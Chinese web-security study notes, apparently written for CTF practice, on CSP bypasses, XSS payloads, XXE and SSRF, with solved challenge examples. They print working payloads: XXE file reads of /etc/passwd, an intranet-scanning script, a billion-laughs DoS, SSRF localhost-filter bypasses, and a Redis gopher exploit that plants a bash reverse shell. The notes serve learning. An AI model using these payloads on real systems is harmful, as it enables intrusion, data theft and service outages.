在设置 CSP 时，一个常见的做法是利用 nonce 来指定哪些 script 可以加载，像这样：

```html
<!DOCTYPE html>
<html>
<head>
  <meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'nonce-abc123';">
</head>
<body>
    <div id=userContent>
      <script src="https://example.com/my.js"></script>
    </div>
    <script nonce=abc123 src="app.js"></script>
</body>
</html>
```

虽然看起来很安全，但是忘记设置了一个指示：`base-uri`，这个指示不会 fallback 到 default

`base` 这个标签的作用是改变所有相对路径所参考的位置，例如：

```html
<!DOCTYPE html>
<html>
<head>
  <meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'nonce-abc123';">
</head>
<body>
    <div id=userContent>
      <base href="https://example.com/">
    </div>
    <script nonce=abc123 src="app.js"></script>
</body>
</html>
```

因为加上了 `<base href="https://example.com/">`，所以 script 载入的 `app.js` 变成了 `https://example.com/app.js`，让攻击者可以载入自己服务器上的脚本

阻止这个绕过方式的解法是在 CSP 中加上 `base-uri` 的规则，例如使用 `base-uri 'none'` 阻挡所有的 base 标签

##### JSONP绕过

JSONP 是一种能够跨来源获取数据的方式，不过我自己觉得比较像是一种古老的、在 CORS 还没成熟前所出现的 workaround

一般来说浏览器会阻止你跟非同源的网页互动，例如说在 `https://blog.huli.tw` 中执行：`fetch('https://example.com')`，会出现：

> Access to fetch at ‘<https://example.com/>‘ from origin ‘[https://blog.huli.tw’](https://blog.huli.tw'/) has been blocked by CORS policy: No ‘Access-Control-Allow-Origin’ header is present on the requested resource. If an opaque response serves your needs, set the request’s mode to ‘no-cors’ to fetch the resource with CORS disabled.

但是有几种元素的加载并不受到同源政策的限制，例如说 `<img>`，毕竟图片本来就有可能从四面八方加载，而且我们用 JavaScript 也读不到图片的内容，所以没什么问题

还有 `<script>` 也是没有限制的，例如说在加载 Google Analytics 或是 Google Tag Manager 的时候就是直接写 `<script src="https://www.googletagmanager.com/gtag/js?id=UA-XXXXXXXX-X"></script>`

因此，就出现了这样一种交换数据的方式，假设现在有个 API 可以拿使用者的资料，他们会提供这样一个路径：`https://example.com/api/users`，回传的内容并不是 JSON，而是一段 JavaScript 程序码：

```js
setUsers([
  {id: 1, name: 'user01'},
  {id: 2, name: 'user02'}
])
```

因此，我的网页就可以通过 `setUsers` 这个 function 去接收数据：

```html
<script>
  function setUsers(users) {
    console.log('Users from api:', users)
  }
</script>
<script src="https://example.com/api/users"></script>
```

但是这样固定写死函数名称很不方便，因此后来常见的一个格式是：`https://example.com/api/users?callback=anyFunctionName`，返回的内容就变成：

```js
anyFunctionName([
  {id: 1, name: 'user01'},
  {id: 2, name: 'user02'}
])
```

如果服务器端没有做好验证，允许传入任意字符的话，就可以使用这样的网址：`https://example.com/api/users?callback=alert(1);console.log`；

如此一来，响应就变成：

```js
alert(1);console.log([
  {id: 1, name: 'user01'},
  {id: 2, name: 'user02'}
])
```

成功在回复里面插入了我们想要的代码，而这个技巧就可以运用在 CSP 的绕过上面。

例如，假设我们允许了一个域的 script，而这个域其实有一个支持 JSONP 的 URL，就可以利用它来绕过 CSP 执行脚本，例如：

```html
<!DOCTYPE html>
<html>
<head>
  <meta http-equiv="Content-Security-Policy" content="script-src https://www.google.com https://www.gstatic.com">
</head>
<body>
  <div id=userContent>
    <script src="https://example.com"></script>
  </div>
  <script async src="https://www.google.com/recaptcha/api.js"></script>
  <button class="g-recaptcha" data-sitekey="6LfkWL0eAAAAAPMfrKJF6v6aI-idx30rKs55Lxpw" data-callback='onSubmit'>Submit</button>
</body>
</html>
```

因为我们会用到 Google 的 reCAPTCHA，所以引入了相关的 script，也在 CSP 中新增了 `https://www.google.com` 这个 domain，否则 `https://www.google.com/recaptcha/api.js` 会被挡下来

但偏偏，这个域名上就有一个支持 JSONP 的 URL：

```html
<!DOCTYPE html>
<html>
<head>
  <meta http-equiv="Content-Security-Policy" content="script-src https://www.google.com https://www.gstatic.com">
</head>
<body>
  <div id=userContent>
    <script src="https://www.google.com/complete/search?client=chrome&q=123&jsonp=alert(1)//"></script>
  </div>
</body>
</html>
```

这样一来，就可以利用它来绕过 CSP，成功执行代码

##### 重定向绕过

例如如下：

```html
<!DOCTYPE html>
<html>
<head>
  <meta http-equiv="Content-Security-Policy" content="script-src http://localhost:5555 https://www.google.com/a/b/c/d">
</head>
<body>
  <div id=userContent>
    <script src="https://www.google.com/test"></script>
    <script src="https://www.google.com/a/test"></script>
    <script src="http://localhost:5555/301"></script>
  </div>
</body>
</html>
```

在 CSP 中设置了 `https://www.google.com/a/b/c/d`，由于路径是可见的，所以 `/test` 和 `/a/test` 的 script 都被 CSP 拦截了

而最后的 `http://localhost:5555/301` 在 server 端会重新导向到 `https://www.google.com/complete/search?client=chrome&q=123&jsonp=alert(1)//`

（想导向这个路径的话，可以在本地起一个服务，不过目标靶机没有导向的话好像也没其他的办法）

```js
// server.js
const express = require('express');
const app = express();
const PORT = 5555;

app.get('/301', (req, res) => {
  res.redirect(301, 'https://www.google.com/complete/search?client=chrome&q=123&jsonp=alert(1)//');
});

app.get('/', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <meta http-equiv="Content-Security-Policy" content="script-src http://localhost:5555 https://www.google.com">
    </head>
    <body>
      <h3>test</h3>
      <script src="http://localhost:5555/301"></script>
    </body>
    </html>
  `);
});

app.listen(PORT, () => {
  console.log(`Server running at http://localhost:${PORT}`);
});
```

因为是重新导向，所以就不看 path 的部分，因此是可以载入的，就完成了对于 path 的绕过

有了这个重定向，就算路径写完整也没用，一样会被绕过

##### 经由 RPO 的绕过

除了刚才讲的这种 redirect 来绕过 path 的限制，在有些服务器上面可以利用一种叫做 RPO（Relative Path Overwrite）的技巧绕过

例如说 CSP 允许的路径是 `https://example.com/scripts/react/`，可以这样绕过：

```html
<script src="https://example.com/scripts/react/..%2fangular%2fangular.js"></script>
```

浏览器最后就会加载 `https://example.com/scripts/angular/angular.js`

会这样是因为对浏览器来说，你加载的是一个位于 `https://example.com/scripts/react/` 下，名为 `..%2fangular%2fangular.js` 的文件，这是符合 CSP 的

但是对某些服务器而言，在收到请求时会先进行解码，就相当于请求 `https://example.com/scripts/react/../angular/angular.js` 这个网址，也就是 `https://example.com/scripts/angular/angular.js`

通过这种浏览器和服务器对网址解析的不一致，就可以绕过路径的规则

解决方法就是不要在服务器端把 `%2f` 看成是 `/`，让浏览器和服务器解析一致，就没有这个问题了

### 攻击方法

#### script标签

```js
<script>alert(1);</script>
```

这是最基本的XSS攻击形式

通过插入`<script>`标签，攻击者可以在受害者的浏览器上执行任意JavaScript代码

#### img标签

```html
<img src=1 onerror=alert("xss")>
```

利用`<img>`标签的`onerror`事件

如果图片加载失败（例如，`src` 设置为不存在的资源），则执行 `onerror` 中的JavaScript代码

这边可以插入以下两篇文章，鉴于本文标题的关系，不作展开

[利用突变XSS绕过DOMPurify 2.0.0-先知社区](https://xz.aliyun.com/news/6017)

[DOM破坏绕过XSSfilter例题_dompurify.sanitize绕过-CSDN博客](https://blog.csdn.net/CQ17743254852/article/details/132545261)

#### input标签

```html
<input onblur=alert("xss") autofocus><input autofocus>
<input onfocus=alert("xss")>
<input onclick=alert("xss")>
<input onmouseover=alert("xss")>
```

`onblur` 事件在元素失去焦点时触发，`onfocus` 在元素获得焦点时触发，`onclick` 在点击时触发，`onmouseover` 在鼠标悬停时触发

“焦点”指的是 **当前正在被用户交互的元素**

1. **键盘焦点**：
   当你按 `Tab` 键时，浏览器会将焦点依次移动到可交互元素（如输入框、按钮、链接等）。此时，该元素会触发 `onfocus` 事件，失去焦点的元素触发 `onblur`
2. **鼠标焦点**：
   点击一个输入框时，光标（caret）会出现在其中，表示它获得了焦点，可以输入文字
3. **视觉表现**：
   大多数浏览器会为当前焦点元素显示**轮廓线（outline）**（如蓝色边框），或高亮效果（可通过 CSS 的 `:focus` 伪类自定义）

#### details标签

```html
<details ontoggle=alert("xss");>
```

利用HTML5的`<details>`标签，当用户切换显示/隐藏详情时，触发`ontoggle`事件

#### svg标签

```html
<svg onload=alert("xss")>
```

使用SVG图像格式的`<svg>`标签。`onload`事件在SVG加载完成时触发，可以用于执行恶意代码

#### select标签

```html
<select onfocus=alert("xss")></select>
<select onfocus=alert("xss") autofocus>
```

在`<select>`标签中使用`onfocus`事件。当下拉列表获得焦点时，触发JavaScript代码

#### iframe标签

```html
<iframe onload=alert("xss")></iframe>
```

利用`<iframe>`标签的`onload`事件。当iframe加载完成后，执行指定的JavaScript代码

#### video标签

```html
<video><source onerror=alert("xss")>
```

通过`<video>`标签中的`<source>`元素的`onerror`事件。如果视频源文件加载失败，将执行错误处理代码

#### audio标签

```html
<audio src=1 onerror=alert("xss")>
```

如果音频文件加载失败，将触发`onerror`事件

#### body标签

```html
<body onload=alert("xss")>
```

当页面加载完成时，会执行此代码

#### textarea标签

```html
<textarea onfocus=alert("xss"); autofocus>
```

当文本区域获得焦点时，将执行指定的JavaScript代码

#### base标签

```html
<base href="http://www.gogle.com" />
<img src="/init//en_All/images/logolw.png" />
```

//`<base>`标签将指定其后的标签默认从”<http://www.gogle.com"取host域名>

如果攻击者在页面中插入了`<base>`标签并指定域名为恶意站点，就可以在远程服务器上伪造数据，劫持当前页面中所有使用“相对路径”的标签

### 部分绕过

#### 括号绕过

```html
<img src=x onerror="javascript:window.onerror=alert;throw 1">
<a onmouseover="javascript:window.onerror=alert;throw 1>
```

当括号被过滤的时候可以使用**throw**来绕过。throw 语句用于当错误发生时抛出一个错误

#### URL绕过

```
// 使用URL编码
// 十进制、八进制、十六进制IP
// 用//代替http://
// 使用中文句号代替英文点号
```

#### 伪协议

```
"><a href=javascript:alert(/xss/)>   o_n和<scr_ipt>过滤
```

#### 利用Function

JS有一个特性是 `Function()();`（注意这一定是要大写）

对于Function()来说，写在其第一个括号内的JS语句会被直接执行，例如：

```js
Function(alert(1))();
```

就可以成功被执行，这里还可以利用`atob()`，它的作用是把后面的base64编码还原（需要去掉=）

```js
Function(atob`YWxlcnQoZG9jdW1lbnQuY29va2llKQ`)();   //反引号代替括号使用，括号也是可以的
```

---

## XML

[XML外部实体（XXE）注入详解 - 渗透测试中心 - 博客园](https://www.cnblogs.com/backlion/p/9302528.html)

[(10 封私信 / 80 条消息) 从原理到实战，详解XXE攻击 - 知乎](https://zhuanlan.zhihu.com/p/661059679)

[从XML相关一步一步到XXE漏洞-先知社区](https://xz.aliyun.com/news/6483)

[【WEB】XXE | 狼组安全团队公开知识库](https://wiki.wgpsec.org/knowledge/ctf/xxe.html)

（这个见的确实不多，甚至是不见了）

### 定义

XML 指可扩展标记语言（Extensible Markup Language)，是一种与HTML类似的纯文本的标记语言，设计宗旨是为了传输数据，而非显示数据。它由三个部分组成，分别是：文档类型定义（Document Type Definition，**DTD**），即XML的布局语言；可扩展的样式语言（Extensible Style Language，**XSL**），即XML的样式表语言；以及可扩展链接语言（Extensible Link Language，**XLL**）

XML使用元素和属性来描述数据。在数据传送过程中，XML始终保留了诸如父/子关系这样的数据结构，其基本格式如下：

```xml
<?xml version="1.0" encoding="UTF-8"?>   // XML生命

<!DOCTYPE  文件名 [
<!ENTITY实体名 "实体内容">                  // 文档类型定义(DTD)
]>

<元素名称 category="属性">

WHiteNight                               // 文档元素

</元素名称>
```

- 所有 XML 元素都须有关闭标签
- XML 标签对大小写敏感
- XML 必须正确地嵌套
- XML 文档必须有根元素
- XML 的属性值须加引号

### DTD

**DTD（Document Type Definition）：**通过定义根节点、元素（ELEMENT）、属性（ATTLIST）、实体（ENTITY）等约束了xml文档的内容按照指定的格式承载数据

![](./images/25.webp)

#### 内部声明

`<!DOCTYPE 根元素 [元素声明]>`

```
<?xml version="1.0"?>
<!DOCTYPE note [                     <!--定义此文档是 note 类型的文档-->
<!ELEMENT note (to,from)>            <!--定义note元素有两个元素-->
<!ELEMENT to (#PCDATA)>              <!--定义to元素为”#PCDATA”类型-->
<!ELEMENT from (#PCDATA)>            <!--定义from元素为”#PCDATA”类型-->
]>
<note>
<to>White</to>
<from>Night</from>
</note>
```

**PCDATA**的意思是被解析的字符数据。PCDATA是会被解析器解析的文本。这些文本将被解析器检查实体以及标记。文本中的标签会被当作标记来处理，而实体会被展开（解析器将实体引用替换为该实体所代表的实际内容）
被解析的字符数据不应当包含任何`&`，`<`，或者`>`字符，需要用`&` `<` `>`实体来分别替换
**CDATA**意思是字符数据，CDATA 是不会被解析器解析的文本，在这些文本中的标签不会被当作标记来对待，其中的实体也不会被展开

例如：

```xml
<element>这是一个 &lt; 示例 &amp; 实体引用。</element>
```

实体展开后：

```xml
这是一个 < 示例 & 实体引用。
```

#### 外部引入

`<!DOCTYPE 根元素名称 SYSTEM "dtd路径">` （外部的DTD文件）

`<!DOCTYPE 根元素 PUBLIC "DTD名称" "DTD文档的URL">` （网上的DTD文件）

示例：

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root-element SYSTEM "test.dtd">
<note>
<to>White</to>
<from>Night</from>
<head>Honkai</head>
<body>StarRailway</body>
</note>
```

test.dtd

```
<!ELEMENT to (#PCDATA)>
<!ELEMENT from (#PCDATA)>
<!ELEMENT head (#PCDATA)>
<!ELEMENT body (#PCDATA)>
```

#### 实体（ENTITY）

实体是用于定义引用普通文本或特殊字符的快捷方式的变量，按照**有无参数分类**，可以分为一般实体和参数实体

一般声明：`<!ENTITY 实体名称 “实体内容”>`，而想要引用一般实体，用 `&实体名称`（引用区域不限）

参数声明：`<!ENTITY % 实体名称 “实体内容”>` ，引用参数实体方法：`%实体名称`（只能在DTD中引用）

**按照使用方式分类**，分为内部声明实体和引用外部实体

内部实体：`<!ENTITY 实体名称 "实体的值">`

```
<?xml version = "1.0" encoding = "utf-8"?>
<!DOCTYPE test [
    <!ENTITY writer "xxx">
    <!ENTITY copyright "Copyright xxx.com">
]>
<test>&writer;©right;</test>
```

外部实体：`<!ENTITY 实体名称 SYSTEM "URI/URL">` 或者 `<!ENTITY 实体名称 PUBLIC "public_ID" "URI">`

```
<?xml version = "1.0" encoding = "utf-8"?>
<!DOCTYPE test [
    <!ENTITY file SYSTEM "file:///flag">
    <!ENTITY copyright SYSTEM "http://www.xxx.com/xxx.dtd">
]>
<author>&file;©right;</author>
```

下面是不同程序所支持的协议

![](./images/26.webp)

### XML注入

XML注入两大要素：**标签闭合和获取XML表结构**

通过闭合前面的尖括号，来达到注入的效果：

```xml
<?xml version="1.0" encoding="utf-8"?>
<manager>
    <admin id="1">
    <username>admin</username>
    <password>admin</password>

    </admin>
    <admin id="2">
    <username>root</username>
    <password>root</password>
    </admin>
</manager>
```

通过拼凑

```xml
admin </password></admin><admin id="3"><name>hack</name><password>hacker</password></admin>
```

来闭合前面的账号密码，然后再创建一个新的账号（管理员权限 ），这样就无需知道原本的管理员密码

### XML外部实体注入(XXE)

**XML External Entity Injection**
XXE漏洞发生在应用程序解析XML输入时，没有禁止外部实体的加载，导致可加载恶意外部文件和代码，造成**任意文件读取、命令执行、内网端口扫描、攻击内网网站、发起Dos攻击**等危害

#### 常见环境

```php
<?php
$xmlfile=file_get_contents('php://input');
$dom=new DOMDocument();                     // 初始化XML解释器
$dom->loadXML($xmlfile);                    // 加载输入的XML内容
$xml=simplexml_import_dom($dom);            // 获取XML文档的节点，失败返回FALSE
$xxe=$xml->xxe;
$str="$xxe \n";
echo $str;
?>
```

测试代码：

用POST传入：

```
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE a [
<!ENTITY file SYSTEM "file:///etc/passwd">    // 这里也可以指定什么盘里的内容，用绝对路径即可
]>
<xml>
<xxe>&file;</xxe>
</xml>
```

即可成功访问/etc/passwd文件

#### 探测内网

用以下payload即可访问内网端口的内部信息

```
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE xxe [
<!ELEMENT name ANY>
<!ENTITY xxe SYSTEM "http://192.168.0.100:80">]>

<root>
<name>&xxe;</name>
</root>
```

如果实在Linux下（这里读取IP地址）

```
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE xxe [
<!ELEMENT name ANY >
<!ENTITY xxe SYSTEM "expect://ifconfig" >]>

<root>
<name>&xxe;</name>
</root>
```

#### DDos攻击

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
	<!ELEMENT root (#PCDATA)>
	<!ENTITY lol "lollollollollollollollollollollollollollollollollollollollollollollollollollollollollollol\n">
	<!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
	<!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
	<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
	<!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
	<!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
	<!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">]>
<root>&lol6;</root>
```

通过定义多层递归引用的实体（变量）让解析的内容以及时间以指数级增长，以实现DDos攻击的效果

### Payload

**php文件读取**

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE xxe [
<!ELEMENT name ANY>
<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=flag.php">]>
<creds>
<user>&xxe;</user>
</creds>
```

**file协议**

```xml
<!DOCTYPE ANY [
    <!ENTITY XXE SYSTEM "file:///flag">
]>
<user>
    <username>
        &XXE;
    </username>
    <password>
        123
    </password>
</user>
```

**SVG**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE note [
<!ENTITY file SYSTEM "要读取的文件路径" >
]>
<svg height="100" width="1000">
  		<text x="10" y="20">&file;</text>
</svg>
```

**过滤System，Public**

```xml
<?xml version="1.0"?>

<!DOCTYPE GVI [

    <!ENTITY % xml "&#60;&#33;&#69;&#78;&#84;&#73;&#84;&#89;&#32;&#120;&#120;&#101;&#32;&#83;&#89;&#83;&#84;&#69;&#77;&#32;&#34;&#102;&#105;&#108;&#101;&#58;&#47;&#47;&#47;&#102;&#108;&#97;&#103;&#46;&#116;&#120;&#116;&#34;&#32;&#62;&#93;&#62;&#10;&#60;&#99;&#111;&#114;&#101;&#62;&#10;&#32;&#32;&#32;&#32;&#32;&#32;&#60;&#109;&#101;&#115;&#115;&#97;&#103;&#101;&#62;&#38;&#120;&#120;&#101;&#59;&#60;&#47;&#109;&#101;&#115;&#115;&#97;&#103;&#101;&#62;&#10;&#60;&#47;&#99;&#111;&#114;&#101;&#62;">

    %xml;

//
<!ENTITY xxe SYSTEM "file:///flag.txt" >]>
<core>
      <message>&xxe;</message>
</core>
```

（用双重编码绕过）

### 例题

[第三届黄河流域公安院校网络安全技能挑战赛 web 全解 - LamentXU - 博客园](https://www.cnblogs.com/LAMENTXU/articles/18894779)

[利用BCEL字节码构造内存马 - F12~ - 博客园](https://www.cnblogs.com/F12-blog/p/18119406)

里面的上传XML文件进行RCE

**[BUUCTF在线评测](https://buuoj.cn/challenges#[NCTF2019]Fake XML cookbook) Fake XML CookBOOK**

用bp抓包账号密码页面，发现是XML结构，且可以看到请求与响应包的携带的数据都是XML格式，并且返回包中的msg标签值与请求包中的username标签值相同，故尝试使用XXE

```
<!DOCTYPE ANY [
    <!ENTITY XXE SYSTEM "file:///flag">
]>
<user>
    <username>
        &XXE;
    </username>
    <password>
        123
    </password>
</user>
```

**[题目 - MoeCTF 2025](https://ctf.xidian.edu.cn/games/22/challenges?challenge=929) 10_revenge**

上来随便输入一点可以看到报错信息：

```
<br />
<b>Warning</b>:  DOMDocument::loadXML(): Start tag expected, '&lt;' not found in Entity, line: 1 in <b>/var/www/html/chapter10.php</b> on line <b>17</b><br />
<阵枢>引魂玉</阵枢>
<解析>未定义</解析>
<输出>未定义</输出>
```

这看起来就是让我们输入XML文档，然后我们看到，有解析和输出标签，不如就用这两个包裹，就有了以下的EXP：

```
<!DOCTYPE ANY [
    <!ENTITY XXE SYSTEM "file:///flag.txt">
]>
<user>
    <输出>
        &XXE;
    </输出>
    <解析>
        123
    </解析>
</user>

<!--
<阵枢>引魂玉</阵枢>
<解析>
        123
    </解析>
<输出>
        flag：moectf{G00d_7o6_4nD_XX3_Unl0ck_St4r_S34l}
    </输出>
-->
```

**[BUUCTF在线评测](https://buuoj.cn/challenges#[NCTF2019]True XML cookbook) True XML Cookbook**

跟上题同理，但是发现没有/flag文件，且/etc/passwd能正常访问

这里学习到一个点，flag可能存在于内网主机上，我们需要通过XXE对内网进行探测

```
<!DOCTYPE ANY [
    <!ENTITY XXE SYSTEM "file:///proc/net/fib_trie">
]>
<user>
    <username>
        &XXE;
    </username>
    <password>
        123
    </password>
</user>
```

然后找到可疑IP网段进行爆破

![](./images/27.webp)

```python
import requests as res
url="http://7935d298-d150-4321-be51-0ba6da571003.node5.buuoj.cn:81/doLogin.php"
rawPayload='<?xml version="1.0"?>'\
         '<!DOCTYPE user ['\
         '<!ENTITY payload1 SYSTEM "http://10.244.166.{}">'\
         ']>'\
         '<user>'\
         '<username>'\
         '&payload1;'\
         '</username>'\
         '<password>'\
         '23'\
         '</password>'\
         '</user>'
for i in range(1,256):
    payload=rawPayload.format(i)
    #payload=rawPayload
    print(str("#{} =>").format(i),end='')
    try:
        resp=res.post(url,data=payload,timeout=0.3)
    except:
        continue
    else:
        print(resp.text,end='')
    finally:
        print('')
```

---

## SSRF

最近刷题时经常有看到SSRF，不如趁机补充一下（本来我还想水一下的）

[从0到1完全掌握 SSRF - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/web/333318.html)

[CTFHUB—SSRF详解_ctfhub ssrf-CSDN博客](https://blog.csdn.net/qq_49422880/article/details/117166929#:~:text=SSRT(Server-Side Request Forgery，服务器端请求伪造)，就是攻击者利用服务器能访问其他的服务器的功能，通过自己的构造服务器请求来攻击与外界不相连接的内网，我们知道内网与外网是不相通的，所以利用这)

[CGI 和 FastCGI 协议的运行原理 - itbsl - 博客园](https://www.cnblogs.com/itbsl/p/9828776.html)

**SSRF(Server-Side Request Forgery:服务器端请求伪造)** 是一种由攻击者构造形成由服务端发起请求的一个安全漏洞，一般来说SSRF是让网站执行链接来达到攻击内网或者访问特定文件（服务端发起，所以它能够请求到相连的内部系统），形成原因大都是由于服务端提供了从其他服务器下载资料的功能或者是访问其他网站的功能而没有对目标地址进行过滤和限制（指定 URL 地址获取网页文本内容，加载指定地址的图片，下载…..）

![](./images/28.webp)

SSRF主要是由于一些危险函数（`file_get_contents()` `readfile()` `fsockopen()` `curl_exec()` `SoapClient`…..）与危险协议（`file://` `gopher` `dict`）产生的

### FASTCGI

- FastCGI 进程管理器启动时会创建一个 主（Master） 进程和多个 CGI 解释器进程（Worker 进程），然后等待 Web 服务器的连接
- Web 服务器接收 HTTP 请求后，将 CGI 报文通过 套接字（UNIX 或 TCP Socket）进行通信，将环境变量和请求数据写入标准输入,转发到 CGI 解释器进程
- CGI 解释器进程完成处理后将标准输出和错误信息从同一连接返回给 Web 服务器
- CGI 解释器进程等待下一个 HTTP 请求的到来

### 危险函数

**file_get_contents() 与 readfile()**

从函数字面上看，就是读取文件然后输出，类似代码如下：

```php
// ssrf.php
<?php
$url = $_GET['url'];;
echo file_get_contents($url);
?>
```

像这种没做任何过滤和限制的源码，直接输入?url=../../../../../etc/passwd即可读取根目录文件

**fsockopen()**

用于打开一个网络连接或者一个 Unix 套接字连接，初始化一个套接字连接到指定主机（hostname），实现对用户指定 url 数据的获取

基本语法 `fsockopen($hostname,$port,$errno,$errstr,$timeout)`，参数分别为主机名/IP地址、端口、错误号（可选）、存储错误描述（可选）、设置连接超时时间（可选）。该函数会使用 socket 跟服务器建立 tcp 连接，进行传输原始数据。 fsockopen() 将返回一个文件句柄，之后可以被其他文件类函数调用`fgets()，fgetss()，fwrite()，fclose()，feof()`如果调用失败，将返回false

类似代码：

```php
// ssrf.php
<?php
$host=$_GET['url'];
$fp = fsockopen($host, 80, $errno, $errstr, 30);
if (!$fp) {
    echo "$errstr ($errno)<br />\n";
} else {
    $out = "GET / HTTP/1.1\r\n";
    $out .= "Host: $host\r\n";
    $out .= "Connection: Close\r\n\r\n";
    fwrite($fp, $out);
    while (!feof($fp)) {
        echo fgets($fp, 128);
    }
    fclose($fp);
}
?>
```

构造?url=www.baidu.com能直接访问百度首页

**curl_exec()**

curl_init(url) 函数初始化一个新的会话，返回一个 cURL 句柄，供 `curl_setopt()` `curl_exec()` `curl_close()` 函数使用

```php
// ssrf.php
<?php
if (isset($_GET['url'])){
	$link = $_GET['url'];
	$curlobj = curl_init(); // 创建新的 cURL 资源
	curl_setopt($curlobj, CURLOPT_POST, 0);
	curl_setopt($curlobj,CURLOPT_URL,$link);
	curl_setopt($curlobj, CURLOPT_RETURNTRANSFER, 1); // 设置 URL 和相应的选项
	$result=curl_exec($curlobj); // 抓取 URL 并把它传递给浏览器
	curl_close($curlobj); // 关闭 cURL 资源，并且释放系统资源

	// $filename = './curled/'.rand().'.txt';
	// file_put_contents($filename, $result);
	echo $result;
}
?>
```

构造?url=www.baidu.com能直接访问百度首页

### 危险协议

**file://**

file://后面跟路径可以访问任意文件：`file:///etc/passwd`

**dict**

`dict` 协议可探测目标端口的开放情况和指纹信息，帮助攻击者判断目标服务类型

利用 `dict` 协议，`dict://ip/info`可获取本地`redis`服务配置信息

配合curl进行`curl dict://ip:port` 根据返回信息判断目标服务是否为Redis等

**gopher协议**

`Gopher` 协议是一种用于在网络上分发、搜索和检索文档的通信协议

`gopher://<host>:<port>/<gopher-path>_<TCP 数据流>`，其中 `<host>` 为服务器主机名或 IP 地址，`<port>` 为端口号，默认为 70，`<gopher-path>` 为资源路径

先先了解一下通常攻击 Redis 的命令，然后转化为 Gopher 可用的协议

```
redis-cli -h $1 flushall
echo -e "\n\n*/1 * * * * bash -i >& /dev/tcp/127.0.0.1/45952 0>&1\n\n"|redis-cli -h $1 -x set 1
redis-cli -h $1 config set dir /var/spool/cron/
redis-cli -h $1 config set dbfilename root
redis-cli -h $1 save
//redis-cli查看所有的keys及清空所有的数据
```

这便是常见的exp，**只需自己更改IP和端口**，改成适配于`Gopher`协议的 URL：

```
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$64%0d%0a%0d%0a%0a%0a*/1 * * * * bash -i >& /dev/tcp/127.0.0.1/45952 0>&1%0a%0a%0a%0a%0a%0d%0a%0d%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0
```

经过url解码便是：

```bash
gopher://127.0.0.1:6379/_*1 $8 flushall *3 $3 set $1 1 $64 */1 * * * * bash -i >& /dev/tcp/127.0.0.1/45952 0>&1 *4 $6 config $3 set $3 dir $16 /var/www/html/ *4 $6 config $3 set $10 dbfilename $4 root *1 $4 save quit
```

**gopher协议发POST包**

类似源码：

```php
<?php
//关闭错误报告
error_reporting(0);
//判断url参数是否存在
if (!isset($_REQUEST['url'])){
    //不存在就跳转到当前根目录
    header("Location: /?url=");
    exit;
}
//初始化curl
$ch = curl_init();
//指定请求的url
curl_setopt($ch, CURLOPT_URL, $_REQUEST['url']);
//告诉curl不返回http头，只返回http正文
curl_setopt($ch, CURLOPT_HEADER, 0);
//允许cURL跟随重定向。如果服务器响应包含重定向，cURL将自动处理。
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_exec($ch);
curl_close($ch);
```

在使用Gopher协议发送POST请求包时，HOST、Content-Type和Content-Length请求头是必不可少的，但是在GET请求中可以没有

**在向服务器发送请求时，首先浏览器会进行一次URL解码，其次服务器收到请求后，在执行curl功能时，进行第二次解码**

我们自己进行第一次URL编码时，编码后要将里面`%0A`全部替换成`%0D0A`（因为`%0A`时ASCII中的换行符），替换完成后，再进行二次编码

最后构造请求：

```
?url=gopher://127.0.0.1:80/二次编码的url
```

### @绕过

如果有些题目会检查必须包含一个地址，可以使用@绕过：

```
http://baidu.com@1.1.1.1
```

这样和<http://1.1.1.1的效果是一样的>

### 用句号替换 “.”

```
127。0。0。1
```

### xip.io 和 xip.name 绕过

```
10.0.0.1.xip.io # 解析到 10.0.0.1
10.0.0.1.xip.name # 解析到 10.0.0.1
```

### 针对127.0.0.1的绕过

`sudo.cc`

`url=http://0/flag.php`（host位数小于三）
`url=http://127.1/flag.php`
`url=http://0x7f.0.0.1/flag.php`
`url=http://0177.0.0.1/flag.php`

`url=http://2130706433/flag.php`

```php
<?php header("Location: http://127.0.0.1/flag.php");
# POST: url=http://your-domain/ssrf.php
```

如果限制host小于5

```
url=http://0/flag.php
url=http://127.1/flag.php
```

`gethostbyname` 是一个简单且实用的函数，用于将主机名解析为 IP 地址

```php
if (!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
    die('ip!'); // 如果 IP 无效或属于私有或保留范围，终止脚本并输出 'ip!'
}
```

1. **`filter_var($ip, FILTER_VALIDATE_IP)`**:
   - 这个函数用于验证 `$ip` 是否是一个有效的 IP 地址（IPv4 或 IPv6）。
2. **`FILTER_FLAG_NO_PRIV_RANGE`**:
   - 这是一个过滤标志，表示 `filter_var` 应该拒绝私有 IP 地址。
   - 私有 IP 地址范围包括：
     - `10.0.0.0 - 10.255.255.255`
     - `172.16.0.0 - 172.31.255.255`
     - `192.168.0.0 - 192.168.255.255`
3. **`FILTER_FLAG_NO_RES_RANGE`**:
   - 这是一个过滤标志，表示 `filter_var` 应该拒绝保留 IP 地址。
